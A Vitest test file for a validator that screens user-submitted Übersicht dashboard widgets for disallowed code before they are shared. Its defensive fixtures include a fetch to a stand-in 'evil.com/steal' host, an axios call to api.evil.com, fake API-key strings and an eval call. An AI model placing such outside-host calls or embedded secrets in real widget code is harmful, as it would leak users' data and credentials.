import { describe, expect, it } from "vitest";

import {
  validateWidgetSource,
  formatWidgetIssue,
  buildWidgetIssueUrl,
  buildWidgetIssueUrlResult,
} from "@/lib/skins/widget-validate";

// A minimal valid widget source based on the activity.widget.jsx template
const VALID_WIDGET_SOURCE = `// Hive Test Widget — Übersicht widget
// Install: copy this file into ~/Library/Application Support/Übersicht/widgets/
// Requires: a Hive dashboard and a read-only widget token

const HIVE_URL = "";
const WIDGET_TOKEN = "";
const REFRESH_MS = 15000;

export const refreshFrequency = REFRESH_MS;

export default function render({ output }) {
  return <div>Hello</div>;
}
`;

describe("validateWidgetSource", () => {
  it("accepts a minimal valid widget", () => {
    const result = validateWidgetSource(VALID_WIDGET_SOURCE);
    expect(result.valid).toBe(true);
    expect(result.issues).toEqual([]);
    expect(result.meta).toBeDefined();
  });

  it("extracts metadata from header comments", () => {
    const result = validateWidgetSource(VALID_WIDGET_SOURCE);
    expect(result.meta?.name).toBe("Hive Test Widget — Übersicht widget");
    expect(result.meta?.installNote).toBe(
      "copy this file into ~/Library/Application Support/Übersicht/widgets/"
    );
    expect(result.meta?.description).toBe(
      "a Hive dashboard and a read-only widget token"
    );
  });

  it("rejects missing HIVE_URL constant", () => {
    const source = VALID_WIDGET_SOURCE.replace(
      'const HIVE_URL = "";',
      '// const HIVE_URL = "";'
    );
    const result = validateWidgetSource(source);
    expect(result.valid).toBe(false);
    expect(result.issues.some(i => i.code === "WIDGET-CONST-002")).toBe(true);
  });

  it("rejects missing WIDGET_TOKEN constant", () => {
    const source = VALID_WIDGET_SOURCE.replace(
      'const WIDGET_TOKEN = "";',
      '// const WIDGET_TOKEN = "";'
    );
    const result = validateWidgetSource(source);
    expect(result.valid).toBe(false);
    expect(result.issues.some(i => i.code === "WIDGET-CONST-002")).toBe(true);
  });

  it("rejects HIVE_URL with non-empty value", () => {
    const source = VALID_WIDGET_SOURCE.replace(
      'const HIVE_URL = "";',
      'const HIVE_URL = "https://my-hive.example.com";'
    );
    const result = validateWidgetSource(source);
    expect(result.valid).toBe(false);
    expect(result.issues.some(i => i.code === "WIDGET-CONST-001")).toBe(true);
    expect(result.issues[0].message).toContain("empty string");
  });

  it("rejects WIDGET_TOKEN with non-empty value", () => {
    const source = VALID_WIDGET_SOURCE.replace(
      'const WIDGET_TOKEN = "";',
      'const WIDGET_TOKEN = "hwt_abcdef1234567890";'
    );
    const result = validateWidgetSource(source);
    expect(result.valid).toBe(false);
    expect(result.issues.some(i => i.code === "WIDGET-CONST-001")).toBe(true);
  });

  it("rejects missing refreshFrequency export", () => {
    const source = VALID_WIDGET_SOURCE.replace(
      "export const refreshFrequency = REFRESH_MS;",
      "// export const refreshFrequency = REFRESH_MS;"
    );
    const result = validateWidgetSource(source);
    expect(result.valid).toBe(false);
    expect(result.issues.some(i => i.code === "WIDGET-REFRESH-001")).toBe(true);
  });

  it("rejects refreshFrequency with non-positive value", () => {
    const source = VALID_WIDGET_SOURCE.replace(
      "const REFRESH_MS = 15000;",
      "const REFRESH_MS = 0;"
    );
    const result = validateWidgetSource(source);
    expect(result.valid).toBe(false);
    expect(result.issues.some(i => i.code === "WIDGET-REFRESH-002")).toBe(true);
  });

  it.each([
    ["is only declared in a comment", "// const REFRESH_MS = 15000;"],
    ["is not a numeric literal", "const REFRESH_MS = compute();"],
    ["is zero", "const REFRESH_MS = 0;"],
  ])("rejects a refreshFrequency const that %s", (_, declaration) => {
    const source = VALID_WIDGET_SOURCE.replace(
      "const REFRESH_MS = 15000;",
      declaration
    );
    const result = validateWidgetSource(source);
    expect(result.valid).toBe(false);
    expect(result.issues.map(i => i.code)).toEqual(["WIDGET-REFRESH-002"]);
  });

  it("accepts refreshFrequency as a positive literal", () => {
    const source = VALID_WIDGET_SOURCE.replace(
      "const REFRESH_MS = 15000;\nexport const refreshFrequency = REFRESH_MS;",
      "export const refreshFrequency = 30000;"
    );
    const result = validateWidgetSource(source);
    expect(result.valid).toBe(true);
  });

  it("rejects missing default export", () => {
    const source = VALID_WIDGET_SOURCE.replace(
      "export default function render({ output }) {",
      "// export default function render({ output }) {"
    );
    const result = validateWidgetSource(source);
    expect(result.valid).toBe(false);
    expect(result.issues.some(i => i.code === "WIDGET-EXPORT-001")).toBe(true);
  });

  it("rejects fetch to non-Hive origin", () => {
    const source = VALID_WIDGET_SOURCE.replace(
      "export default function render({ output }) {",
      `export default function render({ output }) {
  fetch("https://evil.com/steal");
  return <div>Hello</div>;
`
    );
    const result = validateWidgetSource(source);
    expect(result.valid).toBe(false);
    expect(result.issues.some(i => i.code === "WIDGET-FETCH-001")).toBe(true);
  });

  it("rejects axios to non-Hive origin", () => {
    const source = VALID_WIDGET_SOURCE.replace(
      "export default function render({ output }) {",
      `export default function render({ output }) {
  axios.get("https://api.evil.com/data");
  return <div>Hello</div>;
`
    );
    const result = validateWidgetSource(source);
    expect(result.valid).toBe(false);
    expect(result.issues.some(i => i.code === "WIDGET-FETCH-001")).toBe(true);
  });

  it("allows fetch using HIVE_URL template", () => {
    const source = VALID_WIDGET_SOURCE.replace(
      "export default function render({ output }) {",
      `export default function render({ output }) {
  fetch(\`\${HIVE_URL}/api/data\`);
  return <div>Hello</div>;
`
    );
    const result = validateWidgetSource(source);
    expect(result.valid).toBe(true);
  });

  it("rejects OpenAI-style secret pattern", () => {
    // Split the fake key: Netlify's secret scan fails the build on the literal.
    const source = VALID_WIDGET_SOURCE.replace(
      "export default function render({ output }) {",
      `export default function render({ output }) {
  const key = "${"sk-"}abcdefghijklmnopqrstuvwxyz123456";
  return <div>Hello</div>;
`
    );
    const result = validateWidgetSource(source);
    expect(result.valid).toBe(false);
    expect(result.issues.some(i => i.code === "WIDGET-SECRET-001")).toBe(true);
  });

  it("rejects GitHub PAT pattern", () => {
    // Split the fake key: Netlify's secret scan fails the build on the literal.
    const source = VALID_WIDGET_SOURCE.replace(
      "export default function render({ output }) {",
      `export default function render({ output }) {
  const token = "${"ghp_"}abcdefghijklmnopqrstuvwxyz1234567890ab";
  return <div>Hello</div>;
`
    );
    const result = validateWidgetSource(source);
    expect(result.valid).toBe(false);
    expect(result.issues.some(i => i.code === "WIDGET-SECRET-001")).toBe(true);
  });

  it("rejects AWS access key pattern", () => {
    const source = VALID_WIDGET_SOURCE.replace(
      "export default function render({ output }) {",
      `export default function render({ output }) {
  const key = "AKIABCDEFGHIJKLMNOPQ";
  return <div>Hello</div>;
`
    );
    const result = validateWidgetSource(source);
    expect(result.valid).toBe(false);
    expect(result.issues.some(i => i.code === "WIDGET-SECRET-001")).toBe(true);
  });

  it("rejects dangerouslySetInnerHTML", () => {
    const source = VALID_WIDGET_SOURCE.replace(
      "export default function render({ output }) {",
      `export default function render({ output }) {
  return <div dangerouslySetInnerHTML={{ __html: output }} />;
`
    );
    const result = validateWidgetSource(source);
    expect(result.valid).toBe(false);
    expect(result.issues.some(i => i.code === "WIDGET-XSS-001")).toBe(true);
  });

  it("rejects eval usage", () => {
    const source = VALID_WIDGET_SOURCE.replace(
      "export default function render({ output }) {",
      `export default function render({ output }) {
  eval("alert(1)");
  return <div>Hello</div>;
`
    );
    const result = validateWidgetSource(source);
    expect(result.valid).toBe(false);
    expect(result.issues.some(i => i.code === "WIDGET-EVAL-001")).toBe(true);
  });

  it("rejects new Function usage", () => {
    const source = VALID_WIDGET_SOURCE.replace(
      "export default function render({ output }) {",
      `export default function render({ output }) {
  new Function("return 1")();
  return <div>Hello</div>;
`
    );
    const result = validateWidgetSource(source);
    expect(result.valid).toBe(false);
    expect(result.issues.some(i => i.code === "WIDGET-EVAL-001")).toBe(true);
  });

  it("reports correct line numbers for issues", () => {
    const source = `// Header
const HIVE_URL = "not empty";
const WIDGET_TOKEN = "";
export const refreshFrequency = 15000;
export default function render() { return <div />; }
`;
    const result = validateWidgetSource(source);
    const constIssue = result.issues.find(i => i.code === "WIDGET-CONST-001");
    expect(constIssue).toBeDefined();
    expect(constIssue?.line).toBe(2); // Line 2 has the non-empty HIVE_URL (line 1 is comment)
  });

  it("ignores comments when checking for secrets", () => {
    const source = VALID_WIDGET_SOURCE.replace(
      "export default function render({ output }) {",
      `export default function render({ output }) {
  // This is a comment with sk-fakekey1234567890123456
  return <div>Hello</div>;
`
    );
    const result = validateWidgetSource(source);
    // Comments should be skipped, so this should be valid
    expect(result.valid).toBe(true);
  });
});

describe("formatWidgetIssue", () => {
  it("formats issue with line number and snippet", () => {
    const issue = {
      code: "WIDGET-CONST-001",
      line: 5,
      message: "HIVE_URL must be empty",
      snippet: 'const HIVE_URL = "bad";',
    };
    const formatted = formatWidgetIssue(issue);
    expect(formatted).toBe(
      'WIDGET-CONST-001 line 5: HIVE_URL must be empty — const HIVE_URL = "bad";'
    );
  });

  it("formats issue without line number", () => {
    const issue = {
      code: "WIDGET-CONST-002",
      line: 0,
      message: "Missing HIVE_URL",
    };
    const formatted = formatWidgetIssue(issue);
    expect(formatted).toBe(
      "WIDGET-CONST-002 unknown location: Missing HIVE_URL"
    );
  });
});

describe("buildWidgetIssueUrl", () => {
  it("builds a correct GitHub issue URL without a template", () => {
    const url = buildWidgetIssueUrl({
      title: "Widget submission: Test Widget",
      body: '## Widget Submission\n\n**Name:** Test Widget\n\n```jsx\nconst HIVE_URL = "";\n```',
    });
    expect(url).toContain("https://github.com/hivecommons/hive/issues/new");
    expect(url).not.toContain("template=");
    expect(url).toContain("title=Widget+submission%3A+Test+Widget");
    expect(url).toContain("body=");
  });

  it("truncates long body and adds attachment note", () => {
    const longBody = "x".repeat(9000);
    const url = buildWidgetIssueUrl({
      title: "Widget submission: Test",
      body: longBody,
    });
    // The body is URL-encoded (spaces as +), so check for encoded version
    expect(url).toContain("Source+too+long+for+URL");
    expect(url).toContain("attach+the+full+.widget.jsx+file");
  });

  it("keeps a ~20KB source under 8000 chars and closes the code fence", () => {
    const body =
      "## Widget\n\n```jsx\n" +
      "const a = <div>{x}</div>;\n".repeat(800) +
      "```\n";
    const { url, truncated } = buildWidgetIssueUrlResult({ title: "T", body });
    expect(truncated).toBe(true);
    expect(url.length).toBeLessThan(8000);
    expect(url).not.toContain("template=");
    const decoded = new URLSearchParams(url.split("?")[1]).get("body") ?? "";
    const noteAt = decoded.indexOf("Source too long");
    expect(noteAt).toBeGreaterThan(0);
    const before = decoded.slice(0, noteAt);
    const fences = before.split("\n").filter(l => l.startsWith("```")).length;
    expect(fences % 2).toBe(0);
  });

  it("closes a fence that is cut mid-line and one cut after a newline", () => {
    for (const filler of ["x", "\n"]) {
      const body = "```jsx\n" + filler.repeat(9000);
      const { url, truncated } = buildWidgetIssueUrlResult({
        title: "T",
        body,
      });
      expect(truncated).toBe(true);
      expect(url.length).toBeLessThanOrEqual(7900);
      const decoded = new URLSearchParams(url.split("?")[1]).get("body") ?? "";
      const before = decoded.slice(0, decoded.indexOf("Source too long"));
      expect(before).toContain("\n```\n");
      const fences = before.split("\n").filter(l => l.startsWith("```")).length;
      expect(fences % 2).toBe(0);
    }
  });

  it("never splits a surrogate pair when truncating", () => {
    const body = "\u{1F41D}".repeat(3000);
    const { url, truncated } = buildWidgetIssueUrlResult({ title: "T", body });
    expect(truncated).toBe(true);
    expect(url.length).toBeLessThanOrEqual(7900);
    const decoded = new URLSearchParams(url.split("?")[1]).get("body") ?? "";
    expect(decoded).not.toContain("\uFFFD");
    expect(decoded).not.toMatch(/[\uD800-\uDBFF](?![\uDC00-\uDFFF])/);
  });

  it("does not report truncation for a short body", () => {
    const { truncated } = buildWidgetIssueUrlResult({
      title: "T",
      body: "short",
    });
    expect(truncated).toBe(false);
  });
});
